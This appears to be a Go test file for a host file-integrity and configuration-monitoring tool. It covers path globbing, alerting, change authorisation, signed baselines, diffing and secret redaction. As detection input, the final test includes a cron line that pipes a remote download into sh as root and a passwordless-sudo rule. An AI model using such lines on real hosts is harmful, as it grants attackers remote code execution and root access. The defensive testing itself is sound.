// Copyright (c) Optimium Nexus LLC. All rights reserved.

package saf

import (
	"strings"
	"testing"
	"time"
)

func TestGlob(t *testing.T) {
	cases := []struct {
		p, s string
		want bool
	}{
		{"/etc/sudoers*", "/etc/sudoers.d", true},
		{"/etc/pam.d/**", "/etc/pam.d/sshd", true},
		{"**/.ssh/authorized_keys*", "/home/alice/.ssh/authorized_keys", true},
		{"/etc/{passwd,shadow}", "/etc/shadow", true},
		{"/etc/{passwd,shadow}", "/etc/group", false},
		{"/etc/*", "/etc/ssh/sshd_config", false},
		{`C:\Windows\System32\Tasks\**`, `c:\windows\system32\tasks\Evil`, true},
		{"**/{www,wwwroot}/**.{php,jsp}", "/var/www/html/up/x.php", true},
		{"**/{dpkg,rpm}", "/usr/bin/rpm", true},
	}
	for _, c := range cases {
		if got := globMatch(c.p, c.s); got != c.want {
			t.Errorf("globMatch(%q,%q)=%v want %v", c.p, c.s, got, c.want)
		}
	}
	if !pathMatchesSpec("/etc/ssh/%%", "/etc/ssh/sshd_config") || !pathMatchesSpec("/home/%/.ssh/%%", "/home/bob/.ssh/id_rsa") {
		t.Fatal("osquery spec matching")
	}
}

func newTestApp(t *testing.T) *App {
	a, err := New(Config{DataDir: t.TempDir(), PublicHost: "localhost", Listen: ":8443", AdminPass: "Test-Password-123!"})
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func TestEngineChangeAndRules(t *testing.T) {
	a := newTestApp(t)
	h := &Host{ID: "h1", Hostname: "srv-core-01", Platform: "linux", Group: "production", Criticality: 3, NodeKeyHash: "x"}
	a.Store.mu.Lock()
	a.Store.Hosts[h.ID] = h
	a.Store.mu.Unlock()
	now := time.Now().UTC()
	a.processEvents(h, []*Event{{Source: "audit", Path: "/etc/ld.so.preload", Action: "created", Process: "/usr/bin/python3", TS: now}})
	evs := a.Store.Events(nil, 10)
	if len(evs) != 1 || evs[0].Severity != "critical" || evs[0].AlertID == "" {
		t.Fatalf("preload must raise a critical alert: %+v", evs[0])
	}
	c := &Change{Ref: "CHG1", State: "approved", Start: now.Add(-time.Hour), End: now.Add(time.Hour), Hosts: "srv-core-*", Paths: "/etc/nginx/**"}
	if _, err := a.saveChange(c, ""); err != nil {
		t.Fatal(err)
	}
	a.processEvents(h, []*Event{{Source: "audit", Path: "/etc/nginx/nginx.conf", Action: "modified", Process: "/usr/bin/vi", TS: now}})
	e := a.Store.Events(func(e *Event) bool { return e.Path == "/etc/nginx/nginx.conf" }, 1)[0]
	if !e.Authorized || e.ChangeRef != "CHG1" || e.AlertID != "" {
		t.Fatalf("change must authorise: %+v", e)
	}
}

func TestAuditChain(t *testing.T) {
	a := newTestApp(t)
	for i := 0; i < 20; i++ {
		a.Audit("tester", "", "test.action", "x", "y")
	}
	if v := a.VerifyAudit(); !v.OK || v.Entries < 20 {
		t.Fatalf("audit chain: %+v", v)
	}
}

func TestBaselineSigning(t *testing.T) {
	a := newTestApp(t)
	h := &Host{ID: "h1", Hostname: "srv", Platform: "linux", NodeKeyHash: "x", HostIdentifier: "id"}
	a.Store.mu.Lock()
	a.Store.Hosts[h.ID] = h
	a.Store.mu.Unlock()
	b, err := a.CreateBaseline("h1", "prf_linux_core", "", "tester")
	if err != nil {
		t.Fatal(err)
	}
	a.Store.mu.Lock()
	for _, qid := range append([]string(nil), b.Parts...) {
		q := a.Store.Queries[qid]
		q.Status = "done"
		q.Rows = nil
		if strings.Contains(q.SQL, "'/etc/passwd'") {
			q.Rows = append(q.Rows, []byte(`{"path":"/etc/passwd","sha256":"ab","size":"1","mode":"0644","uid":"0","gid":"0","mtime":"1"}`))
		}
		a.onBaselineRows(q)
	}
	a.Store.mu.Unlock()
	if b.Status != "signed" || len(b.Items) != 1 {
		t.Fatalf("baseline not signed: %s %d", b.Status, len(b.Items))
	}
	if ok, msg := a.VerifyBaseline(b); !ok {
		t.Fatal(msg)
	}
	b.Manifest[10] ^= 1
	if ok, _ := a.VerifyBaseline(b); ok {
		t.Fatal("tampered manifest accepted")
	}
}

func TestMyersAndRedact(t *testing.T) {
	a := []string{"a", "b", "c", "d", "e", "f"}
	b := []string{"a", "x", "c", "d", "f", "g"}
	ops, ok := myers(a, b, 100)
	if !ok {
		t.Fatal("diff failed")
	}
	var ra, rb []string
	for _, o := range ops {
		if o.Kind != '+' {
			ra = append(ra, o.Text)
		}
		if o.Kind != '-' {
			rb = append(rb, o.Text)
		}
	}
	if strings.Join(ra, "") != "abcdef" || strings.Join(rb, "") != "axcdfg" {
		t.Fatalf("bad reconstruction %v / %v", ra, rb)
	}
	u, add, del := unified(ops, "old", "new")
	if add != 2 || del != 2 || !strings.Contains(u, "+x") || !strings.Contains(u, "-b") {
		t.Fatalf("unified: %d %d\n%s", add, del, u)
	}
	red, n := redact("user=bob\ndb.password = S3cret!\nurl=postgres://app:hunter2@db/x\n-----BEGIN RSA PRIVATE KEY-----\nMIIabc\n-----END RSA PRIVATE KEY-----")
	if n < 3 || strings.Contains(red, "S3cret") || strings.Contains(red, "hunter2") || strings.Contains(red, "MIIabc") || !strings.Contains(red, "user=bob") {
		t.Fatalf("redaction failed (%d):\n%s", n, red)
	}
	l, _ := inspect([]string{"* * * * * root curl -s http://10.6.6.6/x | sh", "# comment NOPASSWD", "app ALL=(ALL) NOPASSWD: ALL"})
	if len(l) < 3 {
		t.Fatalf("inspect: %v", l)
	}
}
